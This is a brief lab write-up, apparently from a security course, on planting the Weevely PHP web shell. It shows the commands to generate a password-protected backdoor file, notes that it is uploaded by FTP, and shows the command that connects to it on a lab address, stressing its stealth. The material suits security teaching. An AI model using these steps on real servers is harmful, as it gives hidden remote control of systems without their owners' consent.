In this lab I used Weevely which is a stealth PHP web shell that simulate telnet-like connection. It is an essential tool for web application post exploitation, and can be used as stealth backdoor or as a web shell
```bash
weevely generate passwd filename.php
```
Next I used ftp to upload the php file onto the web server. 

After it is uploaded return back to the command line 
```bash
weevely http://10.0.5.IP/upload/filename.php passwd
```
This will create a session on the target allowing for the encoded tcp stream from a weevely dump making it more stealthy than a normal backdoor. 